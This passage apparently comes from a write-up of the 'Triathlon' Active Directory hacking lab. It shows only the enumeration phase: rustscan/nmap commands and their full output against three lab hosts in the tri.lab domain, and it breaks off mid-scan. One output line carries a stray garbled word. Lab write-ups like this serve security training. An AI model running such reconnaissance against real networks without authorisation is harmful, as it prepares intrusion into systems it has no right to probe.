---
description: Hard Active Directory challenge lab
cover: ../.gitbook/assets/triathlon-cover.png
coverY: 0
layout:
  width: default
  cover:
    visible: true
    size: full
    mask: radial
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - active-directory
  - asrep-roasting
  - blind-kerberoasting
  - golden-cerificate
  - esc-7
---

# Triathlon

{% embed url="https://www.hacksmarter.org/courses/13a55ed5-7562-4ca4-a025-4b2b49009d3c" %}

## Enumeration

### Rustscan

```
rustscan -a 10.1.152.69 -- -sCV -oA Nmap/Scan-10.1.152.69
```

```
└─# rustscan -a 10.1.152.69 -- -sCV -oA Nmap/Scan-10.1.152.69
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
RustScan: allowing you to send UDP packets into the void 1200x faster than NMAP

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.1.152.69:80
Open 10.1.152.69:135
Open 10.1.152.69:139
Open 10.1.152.69:445
Open 10.1.152.69:3389
Open 10.1.152.69:49668
Open 10.1.152.69:49669
Open 10.1.152.69:49670
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sCV -oA Nmap/Scan-10.1.152.69" on ip 10.1.152.69
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-22 12:45 +0530
NSE: Loaded 159 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 12:45
Completed NSE at 12:45, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 12:45
Completed NSE at 12:45, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 12:45
Completed NSE at 12:45, 0.00s elapsed
Initiating Ping Scan at 12:45
Scanning 10.1.152.69 [4 ports]
Completed Ping Scan at 12:45, 0.31s elapsed (1 total hosts)
mass_dns: Using DNS server 192.168.1.254
Initiating Parallel DNS resolution of 1 host. at 12:45
mass_dns: 1/1 [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, SY: 0]
Completed Parallel DNS resolution of 1 host. at 12:45, 0.50s elapsed
Initiating SYN Stealth Scan at 12:45
Scanning 10.1.152.69 [8 ports]
Discovered open port 49669/tcp on 10.1.152.69
Discovered open port 139/tcp on 10.1.152.69
Discovered open port 49668/tcp on 10.1.152.69
Discovered open port 49670/tcp on 10.1.152.69
Discovered open port 135/tcp on 10.1.152.69
Discovered open port 445/tcp on 10.1.152.69
Discovered open port 80/tcp on 10.1.152.69
Discovered open port 3389/tcp on 10.1.152.69
Completed SYN Stealth Scan at 12:45, 2.50s elapsed (8 total ports)
Initiating Service scan at 12:45
Scanning 8 services on 10.1.152.69
Completed Service scan at 12:46, 61.35s elapsed (8 services on 1 host)
NSE: Script scanning 10.1.152.69.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 12:46
Completed NSE at 12:46, 20.20s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 12:46
Completed NSE at 12:46, 2.62s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 12:46
Completed NSE at 12:46, 0.00s elapsed
Nmap scan report for 10.1.152.69
Host is up, received echo-reply ttl 126 (0.31s latency).
Scanned at 2026-12-22 12:45:07 IST for 86s

PORT      STATE SERVICE       REASON          VERSION
80/tcp    open  http          syn-ack ttl 126 Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
| http-methods:
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-title: IIS Windows Server
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds? syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
|_ssl-date: 2026-12-22T07:16:33+00:00; +1s from scanner time.
| ssl-cert: Subject: commonName=BIKE-SRV.tri.lab
| Issuer: commonName=BIKE-SRV.tri.lab
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-04T15:08:04
| Not valid after:  2027-04-05T15:08:04
| MD5:     b8df 20b6 8507 b6ea 1625 cfb3 1fdb f034
| SHA-1:   48da ad04 04e8 c8c3 c62a da87 f781 ddef 7afb 3fc4
| SHA-256: 9ec4 7995 40f3 9d4c 67cf 0620 56c5 e88c ebc1 10d4 4ee8 622c 357a 43aa da11 3b28
| -----BEGIN CERTIFICATE-----
| MIIC5DCCAcygAwIBAgIQNlfHSnkmu6RNiNhKcDnZ9DANBgkqhkiG9w0BAQsFADAb
| MRkwFwYDVQQDExBCSUtFLVNSVi50cmkubGFiMB4XDTI2MTAwNDE1MDgwNFoXDTI3
| MDQwNTE1MDgwNFowGzEZMBcGA1UEAxMQQklLRS1TUlYudHJpLmxhYjCCASIwDQYJ
| KoZIhvcNAQEBBQADggEPADCCAQoCggEBALUTaXqbDYFwBbnCBtfyex4TZddf+a6T
| 7cyhZvXt646YrcwmvrZBwfj+KLYX1hC0sRrYdLySCgt253zCGXXFzqu12bdy93P8
| jgL0UfC1+EZU+R19SUw7uZWPKsXFIgJ/IOMuppjL5R7fx7LAphzZvFGrSMLIMJAB
| d5GEDnW1wFEIAZAlv5ZLbCpCnquJDQ53omkp18G2PGCnShUl33x5Xd0kXCmvw+MU
| IpxUKDZooSFf5PVvWDLNbp3vnDZOQr1KAAhAE2i0h+epKTywy0vgAjTl2MPBtVDI
| TeKhoeT/3RrVi1JjRHidJCDl/XxFB1WL3qkQpyV1FaAnEqdyvDp8cgUCAwEAAaMk
| MCIwEwYDVR0lBAwwCgYIKwYBBQUHAwEwCwYDVR0PBAQDAgQwMA0GCSqGSIb3DQEB
| CwUAA4IBAQBdrczAv2/Gq0ny/M5VXW4/xKeNEqdxMi5fSJsfJ/adD2Cf7OxfQvw7
| LuqZIw7KVwPItZ2x2HaLF84qAvJgCLjng9x/KfXX+BDzTXoaLQU+BpoVM72bKhpd
| MeCTT4Kn2OCan8CRPwF3E5Hjf4gkCsGmE3BWM06JAoADG4Lq2MGQeBmOE3RBJ+Kc
| GbMTctCy2RJZUfdB3o4sk0o2rPQX1yJKOGYjt7Hz6r/5uT7L7BDskPby7kpaITTG
| 6ZGspryjplwtfkE9URKMosPuGEfCKaebvCJ4WACpjxwADYuYvXC+T+DXkNTPPhXv
| mJ6wA3lw8c+n4oCBOEsF8IG5xRmgYL3i
|_-----END CERTIFICATE-----
49668/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49669/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49670/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 13651/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 2 (port 40426/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 3 (port 10496/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|   Check 4 (port 16754/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
|_clock-skew: mean: 0s, deviation: 0s, median: 0s
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
| smb2-time:
|   date: 2026-12-22T07:16:12
|_  start_date: N/A
```

* Services : `WMI,SMB,RDP,WINR,HTTP`

```
rustscan -a 10.1.25.137 -- -sCV -Pn -oA Nmap/Scan-10.1.25.137
```

```
└─# rustscan -a 10.1.25.137 -- -sCV -Pn -oA Nmap/Scan-10.1.25.137
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Real hackers hack time ⌛

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.1.25.137:88
Open 10.1.25.137:445
Open 10.1.25.137:53
Open 10.1.25.137:3269
Open 10.1.25.137:3268
Open 10.1.25.137:9389
Open 10.1.25.137:49667
Open 10.1.25.137:49664
Open 10.1.25.137:49669
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sCV -Pn -oA Nmap/Scan-10.1.25.137" on ip 10.1.25.137
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-22 12:49 +0530
NSE: Loaded 159 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevelwindapsear 1 (of 3) scan.
Initiating NSE at 12:49
Completed NSE at 12:49, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 12:49
Completed NSE at 12:49, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 12:49
Completed NSE at 12:49, 0.00s elapsed
mass_dns: Using DNS server 192.168.1.254
Initiating Parallel DNS resolution of 1 host. at 12:49
mass_dns: 1/1 [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, SY: 0]
Completed Parallel DNS resolution of 1 host. at 12:49, 0.50s elapsed
Initiating SYN Stealth Scan at 12:49
Scanning 10.1.25.137 [9 ports]
Discovered open port 445/tcp on 10.1.25.137
Discovered open port 88/tcp on 10.1.25.137
Discovered open port 49667/tcp on 10.1.25.137
Discovered open port 3268/tcp on 10.1.25.137
Discovered open port 9389/tcp on 10.1.25.137
Discovered open port 53/tcp on 10.1.25.137
Discovered open port 49664/tcp on 10.1.25.137
Discovered open port 3269/tcp on 10.1.25.137
Discovered open port 49669/tcp on 10.1.25.137
Completed SYN Stealth Scan at 12:49, 0.31s elapsed (9 total ports)
Initiating Service scan at 12:49
Scanning 9 services on 10.1.25.137
Completed Service scan at 12:50, 58.84s elapsed (9 services on 1 host)
NSE: Script scanning 10.1.25.137.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 12:50
Completed NSE at 12:50, 20.14s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 12:50
Completed NSE at 12:50, 2.11s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 12:50
Completed NSE at 12:50, 0.00s elapsed
Nmap scan report for 10.1.25.137
Host is up, received user-set (0.28s latency).
Scanned at 2026-12-22 12:49:24 IST for 81s

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-22 07:19:31Z)
445/tcp   open  microsoft-ds? syn-ack ttl 126
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: tri.lab, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=RUN-SRV.tri.lab
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:RUN-SRV.tri.lab
| Issuer: commonName=tri-CA/domainComponent=tri
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-10-03T22:41:24
| Not valid after:  2026-10-03T22:41:24
| MD5:     9289 cf22 8991 0cc3 bc3e 0fb1 9e74 9c58
| SHA-1:   e4fb 5962 0ee8 16e4 2a3c 2469 d22c 1ace 168e e138
| SHA-256: 7f20 ecd5 2edb 35fd bbdd 50d5 4f83 6fa9 8c5f c166 eed7 532e 7d85 d7ff 808e b592
| -----BEGIN CERTIFICATE-----
| MIIGCjCCBPKgAwIBAgITKwAAAAL2EP8O5xRgGAAAAAAAAjANBgkqhkiG9w0BAQsF
| ADA7MRMwEQYKCZImiZPyLGQBGRYDbGFiMRMwEQYKCZImiZPyLGQBGRYDdHJpMQ8w
| DQYDVQQDEwZ0cmktQ0EwHhcNMjUxMDAzMjI0MTI0WhcNMjYxMDAzMjI0MTI0WjAa
| MRgwFgYDVQQDEw9SVU4tU1JWLnRyaS5sYWIwggEiMA0GCSqGSIb3DQEBAQUAA4IB
| DwAwggEKAoIBAQC7FIlUzq52Yn/8L9P//DD6GkxWTA+t+erT1hfhEEuEgvSz47yx
| WNKU5e4Dt3v2Ddb9NDcivZIAgWD7OIL/ZnbKCtRhYudNPF5n7CGi58fWhc84pIVL
| SxlquUuLwNa5hLe4zQpByZ22JGNbp/GqtqAQfwDvjmm6U7KEiNMRDy9hWiRifOtp
| kfY0J7HdQzFiFI9dHujDeBmNA3FKyGC/2/oiM51lkvTgHuLtTy+oAV/knJVW3vtg
| qxbOzZVN9M3njZzyhJZriMlK4+MqrbuVo/5P2chf+1Se2cVhYFY+fbPKSLY9ZYRf
| vTDwF3u+JDEEl6JQRyzIKqj3eDsPIzy/+pC9AgMBAAGjggMmMIIDIjAvBgkrBgEE
| AYI3FAIEIh4gAEQAbwBtAGEAaQBuAEMAbwBuAHQAcgBvAGwAbABlAHIwHQYDVR0l
| BBYwFAYIKwYBBQUHAwIGCCsGAQUFBwMBMA4GA1UdDwEB/wQEAwIFoDB4BgkqhkiG
| 9w0BCQ8EazBpMA4GCCqGSIb3DQMCAgIAgDAOBggqhkiG9w0DBAICAIAwCwYJYIZI
| AWUDBAEqMAsGCWCGSAFlAwQBLTALBglghkgBZQMEAQIwCwYJYIZIAWUDBAEFMAcG
| BSsOAwIHMAoGCCqGSIb3DQMHMB0GA1UdDgQWBBQAA+mkgaqR5njjO+GffuLNxCU7
| +jAfBgNVHSMEGDAWgBTnZNUtxzwpAMQT+zkT8x4jaOZB8jCBwQYDVR0fBIG5MIG2
| MIGzoIGwoIGthoGqbGRhcDovLy9DTj10cmktQ0EsQ049U1dJTS1TUlYsQ049Q0RQ
| LENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZp
| Z3VyYXRpb24sREM9dHJpLERDPWxhYj9jZXJ0aWZpY2F0ZVJldm9jYXRpb25MaXN0
| P2Jhc2U/b2JqZWN0Q2xhc3M9Y1JMRGlzdHJpYnV0aW9uUG9pbnQwgbQGCCsGAQUF
| BwEBBIGnMIGkMIGhBggrBgEFBQcwAoaBlGxkYXA6Ly8vQ049dHJpLUNBLENOPUFJ
| QSxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25m
| aWd1cmF0aW9uLERDPXRyaSxEQz1sYWI/Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVj
| dENsYXNzPWNlcnRpZmljYXRpb25BdXRob3JpdHkwOwYDVR0RBDQwMqAfBgkrBgEE
| AYI3GQGgEgQQZEriRZZHoEqmJ7APriKesIIPUlVOLVNSVi50cmkubGFiME4GCSsG
| AQQBgjcZAgRBMD+gPQYKKwYBBAGCNxkCAaAvBC1TLTEtNS0yMS01NDI3OTcyMDUt
| Mzk1MjA1Mjc2Ni0xMTc1MTg3MjAwLTEwMDAwDQYJKoZIhvcNAQELBQADggEBAH5m
| o4pAhCrdqG5ncR/epLOmaC9oCWT1kB09zv5u/60UC0Ak2N+zUIT2i1pTdAcEtJjn
| +A+Lw/O1wo3DC9/T2eWHGtIzJ1VP2ldqYPYT1zAyI2YZ1Yqp30naTGgvEH1dBeR6
| 71WAmljnMH4wRu3+xJAYWmfHNI9sLvloG0EiFuI85Vgq7rGELBxhusvFe/xBitkB
| 9u3T5GMU25wngguDjPvsrzuo804+6WXXO1eESiEIxqgGISqh5gFUBHbdKlCML0t0
| cbvEeNFBoIKLaI6ggFkz5G0ihU5s8t2pk8j8BRQgM/Ux7DuUcQixrSG+fQXVXPCY
| RS3Rkndjll4K9deh6Dw=
|_-----END CERTIFICATE-----
|_ssl-date: 2026-12-22T07:20:43+00:00; -1s from scanner time.
3269/tcp  open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: tri.lab, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-22T07:20:43+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=RUN-SRV.tri.lab
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:RUN-SRV.tri.lab
| Issuer: commonName=tri-CA/domainComponent=tri
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-10-03T22:41:24
| Not valid after:  2026-10-03T22:41:24
| MD5:     9289 cf22 8991 0cc3 bc3e 0fb1 9e74 9c58
| SHA-1:   e4fb 5962 0ee8 16e4 2a3c 2469 d22c 1ace 168e e138
| SHA-256: 7f20 ecd5 2edb 35fd bbdd 50d5 4f83 6fa9 8c5f c166 eed7 532e 7d85 d7ff 808e b592
| -----BEGIN CERTIFICATE-----
| MIIGCjCCBPKgAwIBAgITKwAAAAL2EP8O5xRgGAAAAAAAAjANBgkqhkiG9w0BAQsF
| ADA7MRMwEQYKCZImiZPyLGQBGRYDbGFiMRMwEQYKCZImiZPyLGQBGRYDdHJpMQ8w
| DQYDVQQDEwZ0cmktQ0EwHhcNMjUxMDAzMjI0MTI0WhcNMjYxMDAzMjI0MTI0WjAa
| MRgwFgYDVQQDEw9SVU4tU1JWLnRyaS5sYWIwggEiMA0GCSqGSIb3DQEBAQUAA4IB
| DwAwggEKAoIBAQC7FIlUzq52Yn/8L9P//DD6GkxWTA+t+erT1hfhEEuEgvSz47yx
| WNKU5e4Dt3v2Ddb9NDcivZIAgWD7OIL/ZnbKCtRhYudNPF5n7CGi58fWhc84pIVL
| SxlquUuLwNa5hLe4zQpByZ22JGNbp/GqtqAQfwDvjmm6U7KEiNMRDy9hWiRifOtp
| kfY0J7HdQzFiFI9dHujDeBmNA3FKyGC/2/oiM51lkvTgHuLtTy+oAV/knJVW3vtg
| qxbOzZVN9M3njZzyhJZriMlK4+MqrbuVo/5P2chf+1Se2cVhYFY+fbPKSLY9ZYRf
| vTDwF3u+JDEEl6JQRyzIKqj3eDsPIzy/+pC9AgMBAAGjggMmMIIDIjAvBgkrBgEE
| AYI3FAIEIh4gAEQAbwBtAGEAaQBuAEMAbwBuAHQAcgBvAGwAbABlAHIwHQYDVR0l
| BBYwFAYIKwYBBQUHAwIGCCsGAQUFBwMBMA4GA1UdDwEB/wQEAwIFoDB4BgkqhkiG
| 9w0BCQ8EazBpMA4GCCqGSIb3DQMCAgIAgDAOBggqhkiG9w0DBAICAIAwCwYJYIZI
| AWUDBAEqMAsGCWCGSAFlAwQBLTALBglghkgBZQMEAQIwCwYJYIZIAWUDBAEFMAcG
| BSsOAwIHMAoGCCqGSIb3DQMHMB0GA1UdDgQWBBQAA+mkgaqR5njjO+GffuLNxCU7
| +jAfBgNVHSMEGDAWgBTnZNUtxzwpAMQT+zkT8x4jaOZB8jCBwQYDVR0fBIG5MIG2
| MIGzoIGwoIGthoGqbGRhcDovLy9DTj10cmktQ0EsQ049U1dJTS1TUlYsQ049Q0RQ
| LENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZp
| Z3VyYXRpb24sREM9dHJpLERDPWxhYj9jZXJ0aWZpY2F0ZVJldm9jYXRpb25MaXN0
| P2Jhc2U/b2JqZWN0Q2xhc3M9Y1JMRGlzdHJpYnV0aW9uUG9pbnQwgbQGCCsGAQUF
| BwEBBIGnMIGkMIGhBggrBgEFBQcwAoaBlGxkYXA6Ly8vQ049dHJpLUNBLENOPUFJ
| QSxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25m
| aWd1cmF0aW9uLERDPXRyaSxEQz1sYWI/Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVj
| dENsYXNzPWNlcnRpZmljYXRpb25BdXRob3JpdHkwOwYDVR0RBDQwMqAfBgkrBgEE
| AYI3GQGgEgQQZEriRZZHoEqmJ7APriKesIIPUlVOLVNSVi50cmkubGFiME4GCSsG
| AQQBgjcZAgRBMD+gPQYKKwYBBAGCNxkCAaAvBC1TLTEtNS0yMS01NDI3OTcyMDUt
| Mzk1MjA1Mjc2Ni0xMTc1MTg3MjAwLTEwMDAwDQYJKoZIhvcNAQELBQADggEBAH5m
| o4pAhCrdqG5ncR/epLOmaC9oCWT1kB09zv5u/60UC0Ak2N+zUIT2i1pTdAcEtJjn
| +A+Lw/O1wo3DC9/T2eWHGtIzJ1VP2ldqYPYT1zAyI2YZ1Yqp30naTGgvEH1dBeR6
| 71WAmljnMH4wRu3+xJAYWmfHNI9sLvloG0EiFuI85Vgq7rGELBxhusvFe/xBitkB
| 9u3T5GMU25wngguDjPvsrzuo804+6WXXO1eESiEIxqgGISqh5gFUBHbdKlCML0t0
| cbvEeNFBoIKLaI6ggFkz5G0ihU5s8t2pk8j8BRQgM/Ux7DuUcQixrSG+fQXVXPCY
| RS3Rkndjll4K9deh6Dw=
|_-----END CERTIFICATE-----
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49667/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49669/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Service Info: Host: RUN-SRV; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2026-12-22T07:20:27
|_  start_date: N/A
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 42298/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 2 (port 46901/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 3 (port 47085/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|   Check 4 (port 39635/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
```

* Services : `WMI,LDAP,SMB,RDP,WINRM,Kerberos`
* Domain : `tri.lab`

```
rustscan -a 10.1.63.79 -- -sCV -Pn -oA Nmap/Scan-10.1.63.79
```

```
─# rustscan -a 10.1.63.79 -- -sCV -Pn -oA Nmap/Scan-10.1.63.79
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
TreadStone was here 🚀

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.1.63.79:135
Open 10.1.63.79:445
Open 10.1.63.79:3389
Open 10.1.63.79:49667
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sCV -Pn -oA Nmap/Scan-10.1.63.79" on ip 10.1.63.79
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-22 12:47 +0530
NSE: Loaded 159 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 12:47
Completed NSE at 12:47, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 12:47
Completed NSE at 12:47, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 12:47
Completed NSE at 12:47, 0.00s elapsed
mass_dns: Using DNS server 192.168.1.254
Initiating Parallel DNS resolution of 1 host. at 12:47
mass_dns: 1/1 [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, SY: 0]
Completed Parallel DNS resolution of 1 host. at 12:47, 0.50s elapsed
Initiating SYN Stealth Scan at 12:47
Scanning 10.1.63.79 [4 ports]
Discovered open port 135/tcp on 10.1.63.79
Discovered open port 445/tcp on 10.1.63.79
Discovered open port 49667/tcp on 10.1.63.79
Discovered open port 3389/tcp on 10.1.63.79
Completed SYN Stealth Scan at 12:47, 2.23s elapsed (4 total ports)
Initiating Service scan at 12:47
Scanning 4 services on 10.1.63.79
Completed Service scan at 12:48, 59.32s elapsed (4 services on 1 host)
NSE: Script scanning 10.1.63.79.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 12:48
Completed NSE at 12:48, 20.06s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 12:48
Completed NSE at 12:48, 0.90s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 12:48
Completed NSE at 12:48, 0.00s elapsed
Nmap scan report for 10.1.63.79
Host is up, received user-set (0.28s latency).
Scanned at 2026-12-22 12:47:27 IST for 83s

PORT      STATE SERVICE       REASON          VERSION
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
445/tcp   open  microsoft-ds? syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
| ssl-cert: Subject: commonName=SWIM-SRV.tri.lab
| Issuer: commonName=SWIM-SRV.tri.lab
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-04T15:08:07
| Not valid after:  2027-04-05T15:08:07
| MD5:     e2f6 a399 5bce 36e0 4093 3070 7534 9e49
| SHA-1:   7191 e97f 0a33 7354 86f3 c38a 7412 8682 65c8 7783
| SHA-256: ad4c 319a 9527 1041 b99b 8e92 66f3 da02 b623 d86d 85f7 14e3 2f7d f582 aabb 3286
| -----BEGIN CERTIFICATE-----
| MIIC5DCCAcygAwIBAgIQJ9RiKHnFnYZB5vQaDFhIlzANBgkqhkiG9w0BAQsFADAb
| MRkwFwYDVQQDExBTV0lNLVNSVi50cmkubGFiMB4XDTI2MTAwNDE1MDgwN1oXDTI3
| MDQwNTE1MDgwN1owGzEZMBcGA1UEAxMQU1dJTS1TUlYudHJpLmxhYjCCASIwDQYJ
| KoZIhvcNAQEBBQADggEPADCCAQoCggEBAMp6QyNnZHVqFMP95WQ0fJMLH7LdaXus
| MOsElfQAVgoiRATnWZ4hp50xuodmNjiW49R6/8ZBkxIKG5fUUpgRHZyn6o1Zebmp
| taZ5QvwBQpSjfDSaq1b7HXil9gpEdK8lWq/V6i6UKcNxdX7GchWdQWDS5E4jTer9
| dbZmfUlHcE9H/cQnO6Vt0tBtoT5K8y0RZNvnT83y+I039qNACniYl8ZUrSOaHcc2
| FP76yu5Jp3lvsq3fOqkUPMzhlqLZwnuK+DxWYZtOlL3yfL2ImNcbh7iM1XnCrXOO
| dgKa16MRlWLo3lf6yEi05t1sTi79hobbRuMfD95FepwBUUSXeF/sNwkCAwEAAaMk
| MCIwEwYDVR0lBAwwCgYIKwYBBQUHAwEwCwYDVR0PBAQDAgQwMA0GCSqGSIb3DQEB
| CwUAA4IBAQBwXt9PDqjjrfHgZLI5uLeXIc1Ok8jHvSzhO7nMeOrxG6F1vZKZ11gk
| MMjBpIr6wu//gjR1sUF97YO6joYh6VPSIrfPlk7J0m+GzhyznZmPPcUUQKP4AYrw
| FvYFBz5OeRbXjH947ud4qdUkHZcbheP8Acddq8q0D0qW5wYv8vAI1IBd2sF35m7u
| gUtHhXo/YAZTJO3es3aQPeKm4AAFJi7BZDTIqDjzB//hiSu5M8hKbNTfcYBPQWSe
| QnPBsViZwTSR4cKOUq0osNzNJuPJWl1K4uTqlhQ5okljb9m4W7dQVwsMmsZQT/uQ
| KEzfRDfV2vDxFKzdtow65sbtHxCy3SuB
|_-----END CERTIFICATE-----
|_ssl-date: 2026-12-22T07:18:48+00:00; -1s from scanner time.
49667/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
| smb2-time:
|   date: 2026-12-22T07:18:31
|_  start_date: N/A
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 61556/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 2 (port 60353/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 3 (port 52326/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|   Check 4 (port 48539/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
